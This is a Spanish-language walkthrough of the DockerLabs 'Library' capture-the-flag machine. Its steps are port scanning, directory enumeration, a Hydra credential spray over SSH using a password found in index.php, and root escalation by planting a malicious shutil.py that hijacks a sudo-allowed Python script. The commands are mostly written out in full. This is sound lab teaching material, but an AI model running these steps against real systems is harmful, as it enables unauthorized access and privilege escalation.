# 🕵️ Writeup — *Library* (DockerLabs)

---

## 1) Reconocimiento con Nmap
```bash
nmap -sS -sV -sc -p- 172.17.0.2
```
**Banderas**
- `-sS`: SYN scan (semi-abierto).  
- `-sV`: detección de versiones de servicios.  
- `-sc`: scripts NSE por defecto.  
- `-p-`: todos los puertos TCP (1–65535).  

**Hallazgos**  
Servicios visibles en `22/tcp (SSH)` y `80/tcp (HTTP)`.

---

## 2) Enumeración web (Gobuster)
```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt
```
**Banderas**
- `dir`: modo descubrimiento de directorios/archivos.  
- `-u`: URL objetivo.  
- `-w`: wordlist (dirbuster 2.3-medium).  
- `-x`: extensiones a probar (`php,html,txt`).  

**Hallazgo**  
Se descubre **`index.php`**. Al revisarlo, se observa una **contraseña en texto plano** (`JIFGHDS87GYDFIGD`), pista crítica para acceder al sistema.

---

## 3) Ataque de credenciales (Hydra)
```bash
hydra -L /usr/share/wordlists/rockyou.txt -p JIFGHDS87GYDFIGD ssh://172.17.0.2 -f -t 4
```
**Banderas**
- `-L`: lista de usuarios.  
- `-p`: contraseña fija a probar.  
- `ssh://`: módulo y host objetivo.  
- `-f`: detenerse al primer acierto.  
- `-t 4`: 4 hilos concurrentes.  

**Resultado**  
Se encuentra usuario válido asociado a la contraseña: **carlos**.

---

## 4) Acceso inicial por SSH
```bash
ssh carlos@172.17.0.2
```
Se obtiene acceso al sistema como **carlos**.

---

## 5) Comprobación de privilegios (sudo)
```bash
sudo -l
```
Salida:
```
(ALL) NOPASSWD: /usr/bin/python3 /opt/script.py
```
Esto indica que el usuario `carlos` puede ejecutar el script `/opt/script.py` con Python3 como root y sin contraseña.  
El archivo en sí pertenece a root y **no es editable** directamente, lo que impide insertar código dentro de él.

---

## 6) Escalada de privilegios — *Python Module Hijacking*
Dado que no podemos modificar `/opt/script.py` por ser propiedad de root, se utiliza la técnica de **secuestro de módulo de Python**. Si el script importa módulos estándar (ejemplo `shutil`), Python busca primero en el directorio actual (`/opt`) antes de la librería estándar. Esto permite crear un módulo malicioso con el mismo nombre.

**Crear el módulo malicioso en `/opt`:**
```bash
cat > /opt/shutil.py << 'PY'
import os
# payload: shell como root
os.system("/bin/bash")
PY
```

**Ejecutar el sudo permitido:**
```bash
sudo /usr/bin/python3 /opt/script.py
```

Durante la ejecución, el script intenta `import shutil`.  
Python carga **nuestro `shutil.py` malicioso** en lugar de la librería real → se ejecuta el payload → se abre una shell como root.

---

## 7) Verificación
```bash
whoami
id
```
Salida:
```
root
uid=0(root) gid=0(root) groups=0(root)
```
